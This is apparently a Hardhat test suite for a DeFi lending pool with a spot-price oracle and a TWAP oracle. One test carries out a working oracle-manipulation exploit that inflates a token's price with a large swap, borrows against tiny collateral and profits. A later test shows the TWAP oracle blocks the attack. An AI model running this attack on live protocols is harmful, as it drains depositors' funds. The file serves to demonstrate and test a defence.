import { expect } from "chai";
import { ethers } from "hardhat";
import { Signer } from "ethers";

// Type assertion for contract methods
type ContractWithMethods = any;

export const toWei = (amount: string | number): bigint =>
    ethers.parseEther(amount.toString());
  
  export const fromWei = (amount: string | bigint): string =>
    ethers.formatEther(amount);
  
  export const delay = (ms: number): Promise<void> =>
    new Promise(resolve => setTimeout(resolve, ms));

describe("AssetPool", () => {
  let deployer: Signer,
    user1: Signer,
    user2: Signer,
    deployerAddress: string,
    user1Address: string,
    user2Address: string,
    pairFactory: ContractWithMethods,
    ammRouter: ContractWithMethods,
    fooToken: ContractWithMethods,
    barToken: ContractWithMethods,
    wethToken: ContractWithMethods,
    shareDeployer: ContractWithMethods,
    priceOracle: ContractWithMethods,
    poolConf: ContractWithMethods,
    assetPool: ContractWithMethods,
    priceOracleV2: ContractWithMethods;

  beforeEach(async () => {
    [deployer, user1, user2] = await ethers.getSigners();
    deployerAddress = await deployer.getAddress();
    user1Address = await user1.getAddress();
    user2Address = await user2.getAddress();
    // Deploy contracts in dependency order
    const GenericTokenFactory = await ethers.getContractFactory("GenericToken");
    const WETHFactory = await ethers.getContractFactory("WETH");
    const PairFactoryFactory = await ethers.getContractFactory("PairFactory");
    const AMMRouterFactory = await ethers.getContractFactory("AMMRouter");
    const AssetPoolShareDeployerFactory = await ethers.getContractFactory("AssetPoolShareDeployer");
    const PriceOracleFactory = await ethers.getContractFactory("PriceOracle");
    const AssetPoolFactory = await ethers.getContractFactory("AssetPool");
    const PoolConfigurationFactory = await ethers.getContractFactory("PoolConfiguration");
    const PriceOracleV2Factory = await ethers.getContractFactory("PriceOracleV2");

    // Deploy basic contracts first
    fooToken = await GenericTokenFactory.deploy("Foo Token", "FOO", ethers.parseEther("1000000"), 18);
    barToken = await GenericTokenFactory.deploy("Bar Token", "BAR", ethers.parseEther("1000000"), 18);
    wethToken = await WETHFactory.deploy();
    pairFactory = await PairFactoryFactory.deploy();
    shareDeployer = await AssetPoolShareDeployerFactory.deploy();
    poolConf = await PoolConfigurationFactory.deploy(
      "10000000000000000", // baseBorrowRate = 1%
      "90000000000000000", // optimalSpan = 9%
      "600000000000000000", // excessSpan = 60%
      "900000000000000000", // optimalUtilizationRate = 90%
      "800000000000000000", // collateralRate = 80%
      "1050000000000000000" // liquidationBonusRate = 105%
    );

    // Deploy contracts that depend on others
    ammRouter = await AMMRouterFactory.deploy(await pairFactory.getAddress(), await wethToken.getAddress());
    priceOracle = await PriceOracleFactory.deploy(await ammRouter.getAddress(), await wethToken.getAddress());
    assetPool = await AssetPoolFactory.deploy(await shareDeployer.getAddress(), await priceOracle.getAddress());
    priceOracleV2 = await PriceOracleV2Factory.deploy(await pairFactory.getAddress(), await wethToken.getAddress(), 720, 60);

    for (let token of [wethToken, fooToken, barToken]) {
      // Set allowance of token for AMM Router
      await token.approve(await ammRouter.getAddress(), "1000000000000000000000000000");

      if (token != wethToken) {
        // Create token pair TOKEN/WETH and supply 10 TOKENs and 1 WETH as initial liquidity.
        await ammRouter.addLiquidityETH(
          await token.getAddress(),
          "10000000000000000000",
          0,
          0,
          await deployer.getAddress(),
          Math.floor(Date.now() / 1000) + 10000,
          { value: "1000000000000000000" }
        );
      }

      // Create asset pools for crypto loan and
      await assetPool.initPool(await token.getAddress(), await poolConf.getAddress());

      // set them to active (1)
      await assetPool.setPoolStatus(await token.getAddress(), 1);
    }

    // Wrap 1000 ETH for User1
    await wethToken.connect(deployer).deposit({ value: toWei(1000) });
    await wethToken.connect(user1).deposit({ value: toWei(1000) });
  });

  const getAssetPoolShareContract = async (tokenAddress: string) => {
    const pool = await assetPool.pools(tokenAddress);
    let factory = await ethers.getContractFactory("AssetPoolShare");
    return factory.attach(pool.shareToken);
  };

  it("A user should own asset pool shares after deposit", async () => {
    const depositAmount = toWei(1);
    await fooToken.approve(assetPool.target, depositAmount);
    await assetPool.deposit(fooToken.target, depositAmount);
    const poolShare = await getAssetPoolShareContract(fooToken.target as string);
    expect(await poolShare.balanceOf(deployerAddress)).to.equal(depositAmount);
  });

  it("A user can borrow asset after deposit", async () => {
    // Deployer deposit 100 FOO
    let depositAmount = toWei(100);
    await fooToken.approve(assetPool.target, depositAmount);
    await assetPool.deposit(fooToken.target, depositAmount);

    // User1 deposit 10 WETH
    depositAmount = toWei(10);
    await wethToken.connect(user1).approve(assetPool.target, depositAmount);
    await assetPool.connect(user1).deposit(wethToken.target, depositAmount);

    // User1 borrow 50 FOO (worth 5 ETH) expect success
    const borrowAmount = toWei(50);
    await assetPool.connect(user1).borrow(fooToken.target, borrowAmount);
    // Verify the borrowed share amount is 50
    const pool = await assetPool.getPool(fooToken.target);
    const userPoolData = await assetPool.getUserPoolData(
      user1Address,
      fooToken.target
    );

    expect(pool.totalBorrows).to.equal(borrowAmount);
    expect(pool.totalBorrowShares).to.equal(borrowAmount);
    expect(userPoolData.compoundedBorrowBalance).to.equal(borrowAmount);
    expect(userPoolData.usePoolAsCollateral).to.equal(true);

    // Cannot borrow more than max borrowable value
    await expect(
      assetPool.connect(user1).borrow(fooToken.target, toWei(40))
    ).to.be.revertedWith("ACCOUNT_UNHEALTHY");
  });

  it("A user can repay asset after borrow", async () => {
    // Deployer deposit 100 FOO
    let depositAmount = toWei(100);
    await fooToken.approve(assetPool.target, depositAmount);
    await assetPool.deposit(fooToken.target, depositAmount);

    // User1 deposit 10 WETH
    depositAmount = toWei(10);
    await wethToken.connect(user1).approve(assetPool.target, depositAmount);
    await assetPool.connect(user1).deposit(wethToken.target, depositAmount);

    // User1 borrow 50 FOO (worth 5 ETH) expect success
    const borrowAmount = toWei(50);
    await assetPool.connect(user1).borrow(fooToken.target, borrowAmount);
    await delay(5000);

    // User1 repay FOO token with shares
    await fooToken
      .connect(user1)
      .approve(assetPool.target, await fooToken.totalSupply());

    // The balance is insufficient to repay because of interest grows.
    await expect(
      assetPool.connect(user1).repayByShare(fooToken.target, borrowAmount)
    ).to.be.revertedWithCustomError(fooToken, "ERC20InsufficientBalance");

    // Transfer more Foo Token so user1 have sufficient balance to repay all borrowed shares
    await fooToken.transfer(user1Address, depositAmount);

    const balanceBeforeRepay: bigint = await fooToken.balanceOf(user1Address);
    // Repay successfully!
    await assetPool.connect(user1).repayByShare(fooToken.target, borrowAmount);

    const balanceAfterRepay: bigint = await fooToken.balanceOf(user1Address);
    const repayInterest = balanceBeforeRepay - balanceAfterRepay - borrowAmount;

    // Verify repay interest is greater than 0
    expect(repayInterest).to.greaterThan(0);
  });

  it("A user can withdraw asset after lending", async () => {
    // Deployer deposit 100 FOO
    let depositAmount = toWei(100);
    await fooToken.approve(assetPool.target, depositAmount);
    await assetPool.deposit(fooToken.target, depositAmount);

    // User1 deposit 10 WETH
    depositAmount = toWei(10);
    await wethToken.connect(user1).approve(assetPool.target, depositAmount);
    await assetPool.connect(user1).deposit(wethToken.target, depositAmount);

    // User1 borrow 50 FOO (worth 5 ETH) expect success
    const borrowAmount = toWei(50);
    await assetPool.connect(user1).borrow(fooToken.target, borrowAmount);
    await delay(5000);

    // User1 repay FOO token with shares
    await fooToken
      .connect(user1)
      .approve(assetPool.target, await fooToken.totalSupply());
    await fooToken.transfer(user1Address, depositAmount);
    await assetPool.connect(user1).repayByShare(fooToken.target, borrowAmount);

    // Deployer withdraw all Foo Token that has been deposited
    const balanceBeforeWithdraw: bigint = await fooToken.balanceOf(deployerAddress);
    await assetPool.withdrawByShare(fooToken.target, depositAmount);
    const balanceAfterWithdraw: bigint = await fooToken.balanceOf(deployerAddress);
    const withdrawInterest = balanceAfterWithdraw - balanceBeforeWithdraw - depositAmount;

    // Verify repay interest is greater than 0
    expect(withdrawInterest).to.greaterThan(0);
  });

  it("A user can withdraw asset after lending", async () => {
    // Deployer deposit 100 FOO
    let depositAmount = toWei(100);
    await fooToken.approve(assetPool.target, depositAmount);
    await assetPool.deposit(fooToken.target, depositAmount);

    // User1 deposit 10 WETH
    depositAmount = toWei(10);
    await wethToken.connect(user1).approve(assetPool.target, depositAmount);
    await assetPool.connect(user1).deposit(wethToken.target, depositAmount);

    // User1 borrow 50 FOO (worth 5 ETH) expect success
    const borrowAmount = toWei(50);
    await assetPool.connect(user1).borrow(fooToken.target, borrowAmount);
    await delay(5000);

    // User1 repay FOO token with shares
    await fooToken
      .connect(user1)
      .approve(assetPool.target, await fooToken.totalSupply());
    await fooToken.transfer(user1Address, depositAmount);
    await assetPool.connect(user1).repayByShare(fooToken.target, borrowAmount);

    // Deployer withdraw all Foo Token that has been deposited
    const balanceBeforeWithdraw: bigint = await fooToken.balanceOf(deployerAddress);
    await assetPool.withdrawByShare(fooToken.target, depositAmount);
    const balanceAfterWithdraw: bigint = await fooToken.balanceOf(deployerAddress);
    const withdrawInterest = balanceAfterWithdraw - balanceBeforeWithdraw - depositAmount

    // Verify repay interest is greater than 0
    expect(withdrawInterest).to.greaterThan(0);
  });

  it("Attacker can exploit the crypto to gain profit", async () => {
    // Deployer deposit 1000 FOO
    let depositAmount = toWei(1000);
    await fooToken.approve(assetPool.target, depositAmount);
    await assetPool.deposit(fooToken.target, depositAmount);

    // Deployer deposit 100 WETH
    depositAmount = toWei(100);
    await wethToken.approve(assetPool.target, depositAmount);
    await assetPool.deposit(wethToken.target, depositAmount);

    console.log(
      "BAR price before attack:",
      fromWei(await priceOracle.getPriceInWETH(barToken.target))
    );

    // Attacker (User2) get the balance of ETH before attack
    const ethBalanceBeforeAttack = await ethers.provider.getBalance(
      user2Address
    );

    // Attacker swaps 99 ETH for BAR token
    await ammRouter
      .connect(user2)
      .swapExactETHForTokens(
        0,
        [wethToken.target, barToken.target],
        user2Address,
        Math.floor(Date.now() / 1000) + 10000,
        { value: toWei(99) }
      );

    console.log(
      "BAR price during attack:",
      fromWei(await priceOracle.getPriceInWETH(barToken.target))
    );

    let barBalance = await barToken.balanceOf(user2Address);

    // Attacker deposits 0.26 BAR to crypto loan asset pool
    depositAmount = toWei(0.26);
    await barToken.connect(user2).approve(assetPool.target, depositAmount);
    await assetPool.connect(user2).deposit(barToken.target, depositAmount);

    // Attacker borrows 1000 FOO
    await assetPool.connect(user2).borrow(fooToken.target, toWei(1000));

    // Attacker borrows 100 ETH
    await assetPool.connect(user2).borrow(wethToken.target, toWei(100));
    let wethBalance = await wethToken.balanceOf(user2Address);
    await wethToken.connect(user2).withdraw(wethBalance);

    // Attacker swaps 1000 FOO for ETH
    await fooToken.connect(user2).approve(ammRouter.target, toWei(1000));
    await ammRouter
      .connect(user2)
      .swapExactTokensForETH(
        toWei(1000),
        0,
        [fooToken.target, wethToken.target],
        user2Address,
        Math.floor(Date.now() / 1000) + 10000
      );

    // Attacker swaps remaining BAR for ETH
    barBalance = await barToken.balanceOf(user2Address);
    await barToken.connect(user2).approve(ammRouter.target, barBalance);
    await ammRouter
      .connect(user2)
      .swapExactTokensForETH(
        barBalance,
        0,
        [barToken.target, wethToken.target],
        user2Address,
        Math.floor(Date.now() / 1000) + 10000
      );

    console.log(
      "BAR price after attack:",
      fromWei(await priceOracle.getPriceInWETH(barToken.target))
    );

    // Get the ETH balance of attacker, expect to make profit
    const ethBalanceAfterAttack = await ethers.provider.getBalance(
      user2Address
    );
    expect(ethBalanceAfterAttack).to.greaterThan(ethBalanceBeforeAttack);

    console.log(
      "Attacker's profit in ETH",
      fromWei(ethBalanceAfterAttack - ethBalanceBeforeAttack)
    );
  });

  it("Attacker cannot gain profit with the price oracle v2", async () => {
    // Use v2 as the price oracle
    await assetPool.setPriceOracle(priceOracleV2.target);

    // Deployer deposit 1000 FOO
    let depositAmount = toWei(1000);
    await fooToken.approve(assetPool.target, depositAmount);
    await assetPool.deposit(fooToken.target, depositAmount);

    // User1 deposit 100 WETH
    depositAmount = toWei(100);
    await wethToken.approve(assetPool.target, depositAmount);
    await assetPool.deposit(wethToken.target, depositAmount);

    await barToken.connect(user2).approve(assetPool.target, depositAmount);
    await priceOracleV2.update(fooToken.target, wethToken.target);
    await priceOracleV2.update(barToken.target, wethToken.target);
    // Before attacking, there are some swapping transactions for BAR
    let barPrice;
    await barToken.approve(
      ammRouter.target,
      await barToken.balanceOf(deployerAddress)
    );
    for (let i = 0; i < 480; i++) {
      // Randomly swap ETH to BAR and BAR to ETH
      if (i % 2 == 0) {
        await ammRouter.swapExactETHForTokens(
          0,
          [wethToken.target, barToken.target],
          deployerAddress,
          Math.floor(Date.now() / 1000) + 10000,
          { value: toWei(0.01 + Math.random()) }
        );
      } else {
        await ammRouter.swapExactTokensForETH(
          toWei(0.1 + 10 * Math.random()),
          0,
          [barToken.target, wethToken.target],
          deployerAddress,
          Math.floor(Date.now() / 1000) + 10000
        );
      }
      // Update prices for FOO and BAR tokens
      await priceOracleV2.update(fooToken.target, wethToken.target);
      await priceOracleV2.update(barToken.target, wethToken.target);
    }
    barPrice = await priceOracleV2.getPriceInWETH(barToken.target);
    barPrice = await priceOracle.getPriceInWETH(barToken.target);

    // Attacker swaps 99 ETH for BAR token
    await ammRouter
      .connect(user2)
      .swapExactETHForTokens(
        0,
        [wethToken.target, barToken.target],
        user2Address,
        Math.floor(Date.now() / 1000) + 10000,
        { value: toWei(99) }
      );
    await priceOracleV2.update(fooToken.target, wethToken.target);
    await priceOracleV2.update(barToken.target, wethToken.target);
    let barBalance = await barToken.balanceOf(user2Address);
    barPrice = await priceOracleV2.getPriceInWETH(barToken.target);
    console.log("Price of BAR after manipulate (Oracle v2)", fromWei(barPrice));
    barPrice = await priceOracle.getPriceInWETH(barToken.target);
    console.log("Price of BAR (Oracle v1)", fromWei(barPrice));

    // Attacker deposits all BAR to crypto loan asset pool
    depositAmount = barBalance;
    await assetPool.connect(user2).deposit(barToken.target, depositAmount);

    barPrice = await priceOracleV2.getPriceInWETH(barToken.target);
    // Attacker borrows 99 WETH which is spent for manipulate the price
    await expect(
      assetPool.connect(user2).borrow(wethToken.target, toWei(99))
    ).to.be.revertedWith("ACCOUNT_UNHEALTHY");
  });
});
